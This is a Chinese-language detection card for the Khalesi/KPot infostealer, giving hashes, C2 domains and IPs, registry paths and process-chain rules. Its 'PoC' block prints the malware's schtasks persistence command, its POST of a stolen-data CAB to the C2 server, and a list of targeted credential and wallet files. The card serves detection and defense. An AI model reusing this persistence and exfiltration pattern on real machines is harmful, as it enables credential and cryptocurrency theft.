---
id: defense-detection-khalesi-infostealer-kpot-detection-ioc
title: Khalesi KPot 信息窃取木马检测：VB6/PE 双变种、schtasks /SC MINUTE 建 Eburin 任务、FCI 打 CAB + 10 位数字文件名、GET config.php/ip.php 与 POST regbot.php（boundary 0xd3adc0d3）的 IOC 与行为
type: scenario
domain: defense
path: defense/detection
technique: khalesi-kpot-infostealer-detection-ioc
tags:
- windows
- malware
- infostealer
- khalesi
- kpot
- ioc
- detection
- scheduled-task
- cab
- anti-debug
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1407
  verified_at: '2026-12-20T05:35:00+08:00'
  notes: 已对照原文与25张图逐张核对并修正：schtasks 任务名以截图（图03 UI/图04 反汇编）为准 Eburin（原文正文写作 Ebrin，已在卡内注明）；样本 SHA1/大小/编译时间与原文一致；图06 字符串修正（表单字段 bot_id=%s&x64=%d&is_admin=%d&IL=%d&os_v…，常量 D877F783D5D3EF8C，WS_FTP/Ipswitch\WS_FTP\Sites\ws_ftp，钱包/浏览器字符串）；注册表路径按原文改为 ...\Internet Settings\Zones\SecuritySafe；FCI 回调改正 fnGetTempFileName（图07）并删除无据的 winrpc/QueryInterface、相机图标、x0x3d/AdminShttp、2019-12 等表述；图05 config.php、图19 POST /regbot.php（boundary 0xd3adc0d3、filename=.cab、vnd.ms-cab-compressed、Content-Length 647956、MSCF）、图20 C&C 表、图22 WHOIS 2018-08-27T18:30:49Z、图17 窃取目标表、图18/09 的 10 位数字目录与 CAB*.tmp、图21 键盘布局 0x419/0x42B、图23-25 流程图均一致；未执行样本。
url: /docs/defense/detection/defense-detection-khalesi-infostealer-kpot-detection-ioc/
draft: false
kb_aliases:
- Khalesi 信息窃取
- KPot stealer
- Khalesi IOC
- Eburin 计划任务
- regbot.php 上传被盗数据
- FCI CAB 打包窃密
- CLSID_InternetExplorer 通讯
- seeyouonlineservice.com
---

## 一句话结论

Khalesi（KPot）信息窃取木马以 VB6 变种（`finalvr.exe`/`soft.exe`）和 PE 变种（`Kip1.exe`/`go.exe`/`crsoft.exe`）投放：用 `schtasks /Create /SC MINUTE /TN "Eburin" /TR "C:\ProgramData\Kip1.exe"` 每分钟自启、篡改 Internet Settings ZoneMap 降低安全区、COM 起 `iexplore.exe` 访问 C2，用 FCI（`FCICreate`）把窃取结果打成 CAB 并以 10 位数字命名后 POST 给 `/regbot.php`；其脆弱性可从进程链（taskeng/explorer → 样本）、CAB/10 位数字文件、schtasks 命令行与三类 URL 行为一眼识别。

## 原理

- **家族与命名**：原文标题为 KHALESI INFOSTEALER，文中称安全社区将此恶意软件识别为 KPot 恶意软件的一部分；来源为 enSilo 的分析博客（原文含 enSilo 报告截图）。
- **样本清单（原文表格）**：
  - `finalvr.exe` SHA1 `C37B9B9FEA73C95DE363E8746FF305F4B23F0C28`，786432 字节，VB6 编译，2018-08-29 15:11:00；
  - `Kip1.exe` SHA1 `70DF9DF1FFE20E7EAC54E424C2E76242696904D2`，786432 字节，2018-08-29 15:11:00（与 finalvr.exe 同时间戳；原文称 VB6 变种在 `C:\ProgramData` 释放其自身的另一个变种，即 Kip1.exe，并由 Eburin 计划任务拉起）；
  - `soft.exe` SHA1 `FCF2918829132CD43890129B8255F1D1533E07AB`，87040 字节，2018-08-28 01:06:58；
  - `go.exe` SHA1 `C450634B90CCEAC6F7393D38FEA10453A6010DFE`，471120 字节，编译时间 2007-10-06（时间戳异常早，疑为伪造/旧编译器）；
  - `crsoft.exe` SHA1 `9DCADA7455205B44B5FE69F765CAECCA4F14403C`，146432 字节，2018-08-29 15:24:39；
  - 其它变种 soft.exe：`6ace6f3631ef8773f0af2233595ee5f8d662134c`（221696 字节）、`7dc34dc7936b257830477353f681bdcb6ba3313d`（87040 字节）、`b349e41aa4303e2ec503c66da5e56791b123d11f`（86528 字节）。
- **执行链（图 23–25 enSilo 流程图）**：`explorer.exe` 启动 `soft.exe` → 检测到后拦截（图 25）；`taskeng.exe`（计划任务）拉起 `Kip1.exe`（图 23）；`Kip1.exe` 创建 `cmd.exe` 执行删除（图 24）；样本在 `C:\ProgramData` 释放 `Kip1.exe` 并在本机持久化。
- **持久化**：`schtasks.exe /Create /SC MINUTE /TN "Eburin" /TR "C:\ProgramData\Kip1.exe"`（图 03 任务计划 UI：动作 `Start a prog... "C:\ProgramData\Kip1.exe"`，任务名 `Eburin`，`After triggered, repeat every 00:01:00 indefinitely`；图 04 反汇编字符串 `/Create /SC MINUTE /TN "Eburin" /TR "\"C:\ProgramData\Kip1.exe\""`）。原文正文写作任务名 `Ebrin`，但截图中任务 UI 与命令行字符串均为 `Eburin`，检测应以 `Eburin` 为准。
- **注册表篡改**：`HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings\ZoneMap\UNCAsIntranet`、`...\ZoneMap\AutoDetect`、`...\Internet Settings\Zones\SecuritySafe`（原文如此）、`...\Internet Settings\ProxyEnable` —— 把 UNC 路径/本机划入 Intranet、开 AutoDetect、改安全区，以降低 IE COM 拉取 C2 配置时的安全拦截。
- **网络（图 05/19/20 等请求与字符串截图）**：
  - C2 域名 `seeyouonlineservice[.]com`（图 22 WHOIS 创建于 2018-08-27T18:30:49Z，早于 8-28/8-29 的样本编译）；另一 IOC 域名 `botsphere[.]biz`（分析时仍活跃）；
  - `GET /config.php HTTP/1.1`（`Connection: Keep-Alive`、`Content-Type: application/x-www-form-urlencoded`、`Host: seeyouonlineservice.com`）取配置；
  - `GET /ip.php` 取外网 IP；
  - `POST /regbot.php` 注册机器人并上传数据：`multipart/form-data; boundary=0xd3adc0d3`，`Content-Disposition: form-data; name="zip_file"; filename=".cab"`、`Content-Type: vnd.ms-cab-compressed`，`Content-Length: 647956` 左右，内容以 `MSCF` 开头（CAB）；图 06 字符串中有上传表单字段 `bot_id=%s&x64=%d&is_admin=%d&IL=%d&os_v…`（截图右侧截断）；
  - 硬编码备用 C2 IP：`174.138.48.29`、`46.101.70.183`、`91.217.137.44`、`80.233.248.109`、`101.99.70.55`、`77.222.40.43`。
- **通讯方式**：COM `CoCreateInstance` 的 CLSID `{0002DF01-0000-0000-C000-000000000046}`（CLSID_InternetExplorer，图 10/12 的 `CoCreateInstance` 调用与图 11 的 `rclsid dd 2DF01h` 数据）经 `iexplore.exe` 发起 HTTP 请求（系统代理/IE 设置），而非 WinINet 原始 socket——因此进程链上常看到 `iexplore.exe` 子进程。
- **打包/暂存**：用 FCI（`FCICreate` 及图 07 的 `fnGetTempFileName`/`fnFileOpen`/`fnFileRead`/`fnFileClose`/`fnFileWrite` 等回调，图 08 为 FCI 函数表）生成 CAB；文件落在 `%TEMP%`（图 09 路径 `C:\Users\...\AppData\Local\Temp\`）：`CAB[0-9A-Z]{4}.tmp`（如 `CABD9E6.tmp`、`CAB3FA1.tmp` 等）与 10 位数字命名的文件/目录 `[0-9]{10}`（图 09 有 `2019129954` 文件，图 18 有 `6487044591` 目录，内含 `Grabber\sysinfo.txt`）；发送前设置系统/隐藏属性，发送后删除。
- **反分析**（详见反调试卡）：VB6 变种用 `ntdll!KiUserExceptionDispatcher` 探针；PE 变种把 `ntdll!DbgBreakPoint` 改成 `push ExitProcess; ret`；跳至指令 +1 字节反反编译（图 13/14）；模块循环查 `api-monitor`/`CAPE sandbox`；查 `VBoxGuest.sys`/`VBoxMouse.sys`/`VBoxVideo.sys` 驱动存在则崩溃；东欧键盘布局/语言（俄语 0x419、亚美尼亚语 0x42B 等变体）则跳过回传（GetUserDefaultLangID/GetKeyboardLayoutList）。
- **窃取目标（原文表格）**：浏览器 Firefox/IE/Opera；即时通讯 Skype/Telegram/Discord/PSI/Pidgin；虚拟币 Ethereum/Electrum/Bytecoin/Namecoin/Monero；Windows Harvest User Credentials、General Machine Information；银行卡 Credit Cards；FTP 客户端 FileZilla/WinSCP/TotalCommand/IPSwitch；VPN NordVPN/EarthVPN；游戏 Steam/World of Warcraft。
- **文件/注册表路径（图 06 字符串等）**：
  - FileZilla：字符串 `FileZilla`、`recentservers`、`sitemanager`（即 `%APPDATA%\FileZilla\recentservers.xml`/`sitemanager.xml`）；
  - WinSCP：字符串 `\Martin Prikryl\WinSCP 2\Sessions`（`HKCU\Software\Martin Prikryl\WinSCP 2\Sessions`）；
  - WS_FTP：字符串 `Ipswitch\WS_FTP\Sites\ws_ftp`；
  - 钱包/虚拟币：`wallet.dat`、`key3.db`、`Electrum`、`keystore`、`Ethereum`、`Bytecoin`、`Namecoin`、`monero-project`、`wallet_path`、`Crypto`；
  - 浏览器：`Web Data`、`logins`、`formhistory`、`webappsstore`；
  - 其它图 06 字符串：`D877F783D5D3EF8C`、`CABINET`、`Valve\Steam`、`loginusers`、`accounts`、`iexplore.txt`、`gdiplus.dll` 等。
- **时间**：样本编译时间为 2018-08-28/29，C2 域名创建于 2018-08-27，原文称撰写时该域名已停用。

## 触发条件

- 宿主为 Windows（x86 桌面），用户运行伪装文件（安装包/诱饵）后样本落地。
- 主机/网络侧要观察到以下任意信号：`schtasks` 创建 `Eburin` 分钟级任务（原文正文写作 `Ebrin`）、`C:\ProgramData\Kip1.exe`、10 位数字 CAB/Temp 文件、`iexplore.exe` 由 COM 激活/非浏览器交互拉起、向 `seeyouonlineservice.com`/`botsphere.biz` 或上述 IP 的 `config.php`/`ip.php`/`regbot.php` 请求。
- 沙箱/分析环境中若为东欧语言、存在 VBox 驱动或 api-monitor/CAPE 模块，样本会不产生窃密回传（检测时需注意假阴性）。

## 利用步骤

（检测/排查顺序）

1. 检查计划任务：`schtasks /Query /TN Eburin /V /FO LIST`，或离线解析 `C:\Windows\System32\Tasks\Eburin` 中的 `Command`（应为 `C:\ProgramData\Kip1.exe`，`Schedule` 每分钟重复）。
2. 检查落盘：`C:\ProgramData\Kip1.exe`（SHA1 `70DF9DF1FFE20E7EAC54E424C2E76242696904D2`）；`%TEMP%` 下 `CAB????.tmp`、10 位数字文件/目录（如 `6487044591\Grabber\sysinfo.txt`）。
3. 检查注册表：`HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings\ZoneMap\UNCAsIntranet`、`AutoDetect`、`Zones\SecuritySafe`、`ProxyEnable` 的异常值。
4. 网络侧：DNS/代理日志查 `seeyouonlineservice.com`、`botsphere.biz` 与 IP 列表；HTTP 查 `GET /config.php`、`GET /ip.php`、`POST /regbot.php`（multipart boundary `0xd3adc0d3`，文件名 `.cab`，`Content-Type: vnd.ms-cab-compressed`）。
5. 进程链：`taskeng.exe` 每分钟创建 `Kip1.exe`（图 23）；`Kip1.exe` 创建 `cmd.exe` 执行删除（图 24）；COM 拉起的 `iexplore.exe` 不由用户/explorer 交互启动。
6. 内存/样本静态：查 `FCICreate`、`CoCreateInstance` 的 CLSID_InternetExplorer、`Eburin`、`seeyouonlineservice`、`botsphere` 字符串；查 `ntdll!DbgBreakPoint` 是否被改为 `68 .. C3`（见关联卡）。

## PoC

```text
# 命令行与计划任务
schtasks.exe /Create /SC MINUTE /TN "Eburin" /TR "C:\ProgramData\Kip1.exe"

# 文件特征
C:\ProgramData\Kip1.exe
%TEMP%\CAB[0-9A-Z]{4}.tmp
%TEMP%\[0-9]{10}\Grabber\sysinfo.txt
（发送前带 系统/隐藏 属性，发送后删除）

# 网络
GET  http://seeyouonlineservice[.]com/config.php
GET  http://seeyouonlineservice[.]com/ip.php
POST http://seeyouonlineservice[.]com/regbot.php
     Content-Type: multipart/form-data; boundary=0xd3adc0d3
     name="zip_file"; filename=".cab"; Content-Type: vnd.ms-cab-compressed
     # 文件头 MSCF；图 06 字段串 bot_id=%s&x64=%d&is_admin=%d&IL=%d&os_v…（截断）
备用 IP: 174.138.48.29 46.101.70.183 91.217.137.44 80.233.248.109 101.99.70.55 77.222.40.43
域名: botsphere[.]biz（分析时仍活跃）

# SHA1
finalvr.exe C37B9B9FEA73C95DE363E8746FF305F4B23F0C28 (786432)
Kip1.exe    70DF9DF1FFE20E7EAC54E424C2E76242696904D2 (786432)
soft.exe    FCF2918829132CD43890129B8255F1D1533E07AB (87040)
go.exe      C450634B90CCEAC6F7393D38FEA10453A6010DFE (471120)
crsoft.exe  9DCADA7455205B44B5FE69F765CAECCA4F14403C (146432)

# 注册表
HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings\ZoneMap\UNCAsIntranet
HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings\ZoneMap\AutoDetect
HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings\Zones\SecuritySafe
HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings\ProxyEnable
HKCU\Software\Martin Prikryl\WinSCP 2\Sessions
```

## 变体与关联

- 反调试手法（DbgBreakPoint 改 ExitProcess）见 [[code-analysis-reverse-anti-debug-ntdll-dbgbreakpoint-patch-exitprocess-virtualprotect]]。
- IE COM 拉取配置/通讯：[[pentest-c2-iwbrowser-navigate-avi-masquerade-encrypted-config-fetch]]（同类 CLSID_InternetExplorer 技术；本样本另用 `CoCreateInstance` CLSID_InternetExplorer 起 iexplore 发 `config.php`/`ip.php`/`regbot.php`）。
- 东欧键盘布局门控：[[code-analysis-reverse-anti-debug-getkeyboardlayoutlist-cis-language-gate]]、[[code-analysis-reverse-anti-debug-getuserdefaultlangid-cis-language-gate]]（本样本俄语 0x419/亚美尼亚语 0x42B 门控属于同一类）。
- VBox 驱动检查：[[code-analysis-reverse-anti-debug-domain-join-vbox-driver-check]]（本样本查 `VBoxGuest.sys`/`VBoxMouse.sys`/`VBoxVideo.sys`）。
- 指令 +1 字节反反编译：[[code-analysis-reverse-obfuscation-call5-pop-add-jmp-rax-eb-prefix-misaligned-jmp]] 等重叠/错位指令卡。
- 变体：VB6 变种（finalvr.exe/soft.exe，KiUserExceptionDispatcher 探针 + 释放 Kip1.exe）与 PE 变种（Kip1.exe/go.exe/crsoft.exe，CAB 打包 + regbot 上传）；同家族其它样本与主样本在同一时期编译并连同一 C2 域。

## 检测与防御

- 规则：`schtasks` 创建参数含 `/SC MINUTE` 且 `/TR` 指向 `C:\ProgramData\*.exe`；进程 `iexplore.exe` 父进程非 explorer；临时目录生成 `MSCF` 头 CAB 与 10 位数字文件；进程网络访问上述域名/IP 路径。
- 行为：监控 `FCICreate` + 大量 `RegOpenKeyEx`/浏览器配置读取（Firefox profiles、WinSCP、FileZilla、钱包目录）后紧接 `iexplore.exe` HTTP POST 的进程链。
- 防御：禁用不必要的计划任务创建权限（普通用户写 `C:\Windows\System32\Tasks` 需注意），限制 `C:\ProgramData` 可执行；DNS/代理黑名单上述域名与 IP；对 IE COM 拉起非交互 iexplore 的监控。
- 假阴性提示：东欧语言系统、VBox 驱动存在、或 `api-monitor`/`CAPE sandbox` 模块被加载时样本跳过窃密/崩溃，自动化沙箱可能只看到退出。
